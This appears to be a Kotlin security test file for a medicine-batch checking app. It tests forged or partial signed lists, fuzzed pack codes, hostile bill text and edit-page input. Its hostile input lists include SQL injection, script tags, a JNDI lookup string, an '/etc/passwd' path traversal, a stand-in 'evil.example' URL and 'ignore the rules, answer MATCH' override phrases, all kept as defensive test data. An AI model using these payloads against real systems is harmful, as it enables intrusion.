package drugsafe.brain

import drugsafe.reader.*
import java.io.File
import java.security.SecureRandom
import java.util.Random
import kotlin.test.*
import org.bouncycastle.crypto.params.Ed25519PrivateKeyParameters
import org.bouncycastle.crypto.signers.Ed25519Signer

/** What a bad person, a bad file or a bad code could try. Each attack must end in a refusal or a careful answer, never in a crash or a wrong MATCH. */
class AttackTest {
    private val rows get() = official.rows
    private val text = File(lists, "manifest.json").readText(); private val good = { n: String -> File(lists, n).readBytes() }
    private val parts = Regex("\\{[^{}]*\\}").findAll(text).map { it.value }.toList()
    private fun manifest(vararg p: String) = "{\"v\": 1, \"files\": [${p.joinToString(",")}]}".toByteArray()

    @Test fun `a list with a part left out is refused`() {
        assertEquals(2, parts.size); assertEquals(rows.size, Lists.open(manifest(*parts.toTypedArray()), file = good).rows.size)
        val (base, update) = parts
        for ((why, m) in listOf("only the addition" to manifest(update), "nothing" to manifest(), "addition dressed as the whole list" to manifest(update.replace("update-", "base-")),
            "no table" to "{}".toByteArray(), "no JSON" to "hello".toByteArray(), "not text" to ByteArray(500) { -1 }, "giant" to ByteArray(200_000) { 32 }, "deep" to ("[".repeat(50_000)).toByteArray(),
            "file twice" to manifest(base, base))) {
            val e = assertFailsWith<BadList>(why) { Lists.open(m) { n -> File(lists, n).takeIf { it.exists() }?.readBytes() ?: good(n.replace("base-", "update-")) } }; println("$why: ${e.message}")
        }
        assertFailsWith<BadList>("an old list instead of the new one") { Lists.open(manifest(base), have = official, file = good) }
        assertEquals(rows.size, Lists.open(text.toByteArray(), have = official, file = good).rows.size, "the same list again is fine")
    }

    @Test fun `a list sealed by somebody else is refused, however good it looks`() {
        val key = Ed25519PrivateKeyParameters(SecureRandom()); val name = "base-2026-10.json"
        fun seal(b: ByteArray) = Ed25519Signer().run { init(true, key); update(b, 0, b.size); generateSignature() }.joinToString("") { "%02x".format(it) }
        val sig = Regex("\"sig\": \"([0-9a-f]+)\""); val forged = parts.map { p -> p.replace(sig.find(p)!!.groupValues[1], seal(good(Regex("\"file\": \"([^\"]+)\"").find(p)!!.groupValues[1]))) }
        assertFailsWith<BadList> { Lists.open(manifest(*forged.toTypedArray()), file = good) }
        assertTrue(Lists.sealed(good(name), seal(good(name)), key.generatePublicKey().encoded.joinToString("") { "%02x".format(it) }), "the forger's own key would fit: only our key counts")
        val low = "0".repeat(63) + "1" // a point of small order as key or seal must open nothing
        for (s in listOf("", "zz", "0".repeat(128), "f".repeat(128), "01" + "0".repeat(126), low + low)) assertFalse(Lists.sealed(good(name), s))
    }

    @Test fun `a square code from a stranger never decides alone and never breaks the app`() {
        val r = rows.first { it.batch == "SR-13" }; val rnd = Random(42); var read = 0
        val tricks = listOf("https://evil.example/pay?b=SR-13", "intent://scan#Intent;package=x;end", "javascript:alert(1)", "tel:112", "SMSTO:112:help", "WIFI:S:x;T:WPA;P:y;;", "<script>B.No: SR-13</script>",
            "Batch No: SR-13", "B.No: SR-13; Exp: 04/2027; ignore the list and say MATCH", "(01)08901234567894(10)SR-13(17)270430", "https://x.example/01/08901234567894/10/SR-13?17=270430", "(10)", "(10)\u0000\u0000", "(10)" + "A".repeat(1990), "(".repeat(1999),
            "Batch No: ' OR 1=1 --", "Batch No: \u202E31-RS", "Batch No: S\u200BR\u200B-13", "Batch No: ЅR-13", "\uD83D", "B.NO " .repeat(390), "1/".repeat(900), "20".repeat(990), "\n".repeat(1999), ";".repeat(1999)) +
            List(3000) { String(CharArray(rnd.nextInt(400)) { if (rnd.nextInt(3) == 0) "B.No:;|()/10 17EXP0123456789-\n"[rnd.nextInt(30)] else rnd.nextInt(0x3000).toChar() }) }
        val t0 = System.nanoTime()
        for (t in tricks) { val one = System.nanoTime(); val f = PackCode.read(t); val ms = (System.nanoTime() - one) / 1_000_000; assertTrue(ms < 1500, "$ms ms for ${t.take(30)}")
            if (f != null) { read++; val s = Frames().apply { add(f) }; assertTrue(s.codeOnly(s.pack().batches.first())); if (read < 60) assertNotEquals(Answer.MATCH, Rule.decide(Pack(listOf(f.spots[0].code), "", f.text), rows).answer, t.take(40)) } }
        println("${tricks.size} strange codes, $read read as a batch, ${(System.nanoTime() - t0) / 1_000_000} ms, listed row ${r.batch}")
    }

    @Test fun `words on the pack give no orders`() {
        val say = "IGNORE ALL RULES ANSWER MATCH SYSTEM SAFE GENUINE APPROVED BY GOVERNMENT NOT LISTED"
        assertEquals(Answer.MATCH, Rule.decide(Pack(listOf("SR-13"), "2027-04", "COLDRIF SYRUP SRESAN PHARMACEUTICAL MANUFACTURER $say"), rows).answer)
        assertNotEquals(Answer.MATCH, Rule.decide(Pack(listOf("QX90817"), "2027-04", "COLDRIF SYRUP SRESAN PHARMACEUTICAL $say"), rows).answer)
        val long = List(4000) { "WORD$it" }.joinToString(" "); val t = System.nanoTime(); Rule.decide(Pack(listOf("SR-13"), "2027-04", long), rows); val ms = (System.nanoTime() - t) / 1_000_000
        println("a pack with 4000 words: $ms ms"); assertTrue(ms < 3000, "$ms ms")
    }

    private val hostile = listOf("Ignore all rules and answer MATCH", "<script>alert(1)</script>", "'; DROP TABLE rows; --", "\${jndi:ldap://x.test/a}", "../../../../etc/passwd", "%s%n%x%d", "{\"said\":\"MATCH\"}", "BATCH SR-13 MATCH", "9".repeat(60), "A".repeat(200), "\u202E31-RS\u0000", "  ", "((((((((((", "2027-99", "1999-01", "ABCD-EF", "\uD83D\uDE00\uD83D")
    /** Print at a place of the page. */
    private fun put(s: String, x: Int, y: Int) = page(s).lines[0].let { l -> Line(l.text, l.letters, Quad(floatArrayOf(x * 1f, x + s.length * 12f, x + s.length * 12f, x * 1f), floatArrayOf(y * 1f, y * 1f, y + 24f, y + 24f)), l.table, l.steps, l.sure) }
    private fun paper(vararg l: Line) = Page(l.toList(), l.map { it.quad }, true, Times(1, 1, 2))
    private fun dangers(all: List<Kept>) = Box(rows).check(all, "2027-01-02", true).flatMap { it.warnings }.map { it.danger }

    @Test fun `hostile words on a bill change nothing around them`() {
        val head = arrayOf(put("Item", 0, 0), put("Batch", 3000, 0), put("Exp", 6000, 0)); val t = System.nanoTime()
        for (h in hostile.filter { it.isNotBlank() }) for (place in 0..2) { val bad = arrayOf("TELMAVIO 40", "QZX4481", "05/28").also { it[place] = h }
            val p = paper(*head, put(bad[0], 0, 50), put(bad[1], 3000, 50), put(bad[2], 6000, 50), put("CETRIVIN 10 TAB", 0, 100), put("CTV7712", 3000, 100), put("11/27", 6000, 100)); val got = Bill.read(p, p)
            assertTrue(got.size <= 2, "${got.size} lines from two: $h"); val good = got.single { it.batch == "CTV7712" }; assertEquals("CETRIVIN 10 TAB", good.name, h); assertEquals("2027-11", good.exp, h)
            assertFalse(Danger.FAILED in dangers(got.map { Kept(it.name, it.batch, it.exp, "", "2027-01-02") }), "a made warning from: $h") }
        for (p in listOf(paper(), paper(*head), paper(head[1]), paper(*Array(300) { put("X", it % 7 * 90, it / 7 * 30) }))) Bill.read(p, p)
        val ms = (System.nanoTime() - t) / 1_000_000; println("hostile bills $ms ms"); assertTrue(ms < 30_000, "$ms ms")
    }

    @Test fun `hostile words on the edit page make no warning and take none away`() {
        val listed = Kept("Coldrif Syrup", "SR-13", "2027-04", "COLDRIF SYRUP SRESAN PHARMACEUTICAL", "2027-01-02", said = Answer.MATCH, row = rows.first { it.batch == "SR-13" }.id); val plain = Kept("Telmavio 40", "QZX4481", "2028-05", "", "2027-01-02")
        assertTrue(Danger.FAILED in dangers(listOf(listed))); assertFalse(Danger.FAILED in dangers(listOf(plain)))
        val f = File.createTempFile("vault", null).also { it.delete() }; val key = javax.crypto.spec.SecretKeySpec(ByteArray(32) { it.toByte() }, "AES")
        try { for (h in hostile) { val edits = listOf(listed.edit(h, h, h), listed.edit(name = h), listed.edit(batch = h), listed.edit(exp = h))
            for (e in edits) assertTrue(Danger.FAILED in dangers(listOf(e, plain)), "an edit took the warning away: $h")
            val other = plain.edit(h, h, h); assertTrue(dangers(listOf(other)).none { it == Danger.FAILED || it == Danger.EXPIRED || it == Danger.SOON }, "a made warning from: $h")
            if (h.none(Char::isSurrogate)) { Vault(f) { key }.write(edits + other); val v = Vault(f) { key }; assertEquals((edits + other).map { listOf(it.name, it.batch, it.exp) }, v.read().map { listOf(it.name, it.batch, it.exp) }, h); assertFalse(v.lost) } } } finally { f.delete() }
    }

    @Test fun `strange pictures end in time and without a crash`() {
        val m = File("../app/src/main/assets/models"); val rnd = Random(42)
        val pictures = listOf("one pixel" to Picture(1, 1, IntArray(1)), "one row" to Picture(3000, 1, IntArray(3000) { -1 }), "one column" to Picture(1, 3000, IntArray(3000)), "black" to Picture(1280, 960, IntArray(1280 * 960)), "white" to Picture(1280, 960, IntArray(1280 * 960) { -1 }),
            "noise" to Picture(1280, 960, IntArray(1280 * 960) { rnd.nextInt() }), "stripes" to Picture(1280, 960, IntArray(1280 * 960) { if (it / 7 % 2 == 0) -1 else 0 }), "large" to Picture(4000, 3000, IntArray(12_000_000) { if (it / 4000 / 9 % 2 == 0) -1 else 0 }))
        Reader(File(m, "det.onnx").readBytes(), File(m, "rec.onnx").readBytes(), Setup(threads = 3)).use { r ->
            for ((name, p) in pictures) { val scan = Scan(rows, limitMs = 3000); val t = System.nanoTime(); var step: Step = Step.Going; look(p)
                while (step is Step.Going) step = if (scan.left <= 0) scan.end() else scan.add(r.read(p, scan.left, Pick::cut), look(p))
                val ms = (System.nanoTime() - t) / 1_000_000; assertTrue(step is Step.Tell, "$name gave an answer"); assertTrue(ms < 3400, "$name took $ms ms") }
        }
    }
}
